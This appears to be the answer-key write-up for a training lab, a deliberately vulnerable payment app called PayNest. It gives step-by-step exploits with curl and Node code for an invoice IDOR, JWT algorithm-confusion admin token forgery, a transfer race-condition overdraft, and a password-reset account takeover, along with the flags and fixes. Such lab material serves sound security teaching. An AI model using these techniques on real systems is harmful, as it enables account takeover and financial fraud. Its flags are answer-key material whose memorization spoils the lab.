# PayNest — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution paynest`.

Start with `bountylab start paynest`. Direct URLs while hostnames are not
configured: web `http://127.0.0.1:18081`, API `http://127.0.0.1:18082`
(or `http://paynest.bountylab.local` / `http://api.paynest.bountylab.local`
after `bountylab hosts add`).

Accounts: `alice@test.local / Alice#2026` (start here),
`bob@test.local / Bob#2026` (victim).

Log in and keep the token:

```powershell
$login = curl.exe -s -X POST http://127.0.0.1:18082/api/auth/login `
  -H "Content-Type: application/json" `
  -d '{"email":"alice@test.local","password":"Alice#2026"}' | ConvertFrom-Json
$alice = $login.token
```

---

## 1. `idor-invoice-notes` (high, CWE-639, 300 points)

**Root cause:** `GET /api/invoices/:id` looks the invoice up by id only:

```js
db.query('SELECT * FROM invoices WHERE id = $1', [req.params.id])
```

…without checking that the invoice belongs to the caller.

**Exploit:**

1. List your own invoices as Alice:

   ```powershell
   curl.exe -s http://127.0.0.1:18082/api/invoices -H "Authorization: Bearer $alice"
   ```

   Alice owns invoice ids 1 and 2.

2. Request the next ids:

   ```powershell
   curl.exe -s http://127.0.0.1:18082/api/invoices/3 -H "Authorization: Bearer $alice"
   ```

3. The response is Bob's invoice #3 including internal `notes`:

   ```
   FLAG{3d0r_1nvo1c3s_l34k_1nt3rn4l_n0t3s}
   ```

**Fix:** `SELECT * FROM invoices WHERE id = $1 AND account_id = $2` with
`req.user.sub`, and return 404 (not 403) on mismatch.

---

## 2. `jwt-algorithm-confusion` (critical, CWE-347, 500 points)

**Root cause:** the API verifies tokens with

```js
jwt.verify(token, PUBLIC_KEY, { algorithms: ['RS256', 'HS256'] })
```

When a token says `alg: HS256`, jsonwebtoken treats the RSA **public key
PEM** as the HMAC secret. The public key is, of course, public.

**Exploit:**

1. Fetch the public key:

   ```powershell
   curl.exe -s http://127.0.0.1:18082/api/pubkey
   ```

2. Forge an admin token signed HS256 with that key as the secret:

   ```js
   // node -e "..." with jsonwebtoken installed
   const jwt = require('jsonwebtoken');
   const fs = require('fs');
   const pub = fs.readFileSync('public.pem', 'utf8');
   const token = jwt.sign(
     { sub: 3, email: 'admin@paynest.test', role: 'admin', name: 'PayNest Admin' },
     pub,
     { algorithm: 'HS256' }
   );
   console.log(token);
   ```

3. Call the admin endpoint with it:

   ```powershell
   curl.exe -s http://127.0.0.1:18082/api/admin/audit-log -H "Authorization: Bearer <forged>"
   ```

4. The audit log entry contains:

   ```
   FLAG{jw7_hs_c0nfus10n_f0rg3s_4dm1n_4ud1t}
   ```

**Fix:** pin the expected algorithm (`algorithms: ['RS256']`), never mix
symmetric and asymmetric verification with the same key, and check
`typ`/issuer/audience.

---

## 3. `transfer-race-overdraft` (high, CWE-362, 400 points)

**Root cause:** `/api/wallet/transfer` does a non-atomic check-then-write:

```js
if (Number(sender.balance) < value) return 400;   // check
await db.query('UPDATE accounts SET balance = balance - $1 WHERE id = $2', ...); // write
```

Concurrent requests all read the same balance and all pass the check.

**Exploit:**

Alice starts with 1250. Fire several transfers of 1000 at Bob at once
(each request alone would be allowed only once):

```powershell
$body = '{"to":"bob@test.local","amount":1000}'
1..5 | ForEach-Object -Parallel {
  curl.exe -s -X POST http://127.0.0.1:18082/api/wallet/transfer `
    -H "Content-Type: application/json" -H "Authorization: Bearer $using:alice" `
    -d $using:body
} -ThrottleLimit 5
```

Then check the wallet:

```powershell
curl.exe -s http://127.0.0.1:18082/api/wallet/me -H "Authorization: Bearer $alice"
```

The balance is now negative and the response exposes the collections note:

```
FLAG{r4c3_tr4nsf3r_0v3rdr4ft_4ud1t_c0d3}
```

**Fix:** one atomic statement, checking the affected row count:

```sql
UPDATE accounts SET balance = balance - $1 WHERE id = $2 AND balance >= $1;
```

…or `SELECT ... FOR UPDATE` inside a transaction. Never separate the
check from the write.

---

## 4. `reset-request-idor` (critical, CWE-639, 500 points)

**Root cause:** the reset status endpoint exposes the reset token and
checks no ownership:

```js
GET /api/auth/reset/:requestId  →  { id, email, token, used }
```

Request ids are sequential integers.

**Exploit (account takeover chain):**

1. Trigger a reset for the victim:

   ```powershell
   curl.exe -s -X POST http://127.0.0.1:18082/api/auth/forgot `
     -H "Content-Type: application/json" -d '{"email":"bob@test.local"}'
   ```

2. Walk the ids — the status endpoint leaks Bob's token:

   ```powershell
   curl.exe -s http://127.0.0.1:18082/api/auth/reset/1
   ```

3. Set a new password with the leaked token:

   ```powershell
   curl.exe -s -X POST http://127.0.0.1:18082/api/auth/reset `
     -H "Content-Type: application/json" `
     -d '{"token":"<bob token>","password":"Pwned#2026"}'
   ```

4. Log in as Bob and read his support tickets:

   ```powershell
   $bobLogin = curl.exe -s -X POST http://127.0.0.1:18082/api/auth/login `
     -H "Content-Type: application/json" `
     -d '{"email":"bob@test.local","password":"Pwned#2026"}' | ConvertFrom-Json
   curl.exe -s http://127.0.0.1:18082/api/support/tickets -H "Authorization: Bearer $($bobLogin.token)"
   ```

   Bob's ticket body contains:

   ```
   FLAG{r3s3t_r3qu3st_1d0r_t4k30v3r_t1ck3t}
   ```

**Fix:** never return the reset token from any endpoint (it belongs in the
email only), use unguessable ids (random UUIDs), check that the requester
owns the request, and expire/one-time-use tokens.

---

## All flags

After all four bugs are submitted, `bountylab list` shows `4/4` for
PayNest and `bountylab solution paynest` prints this file.
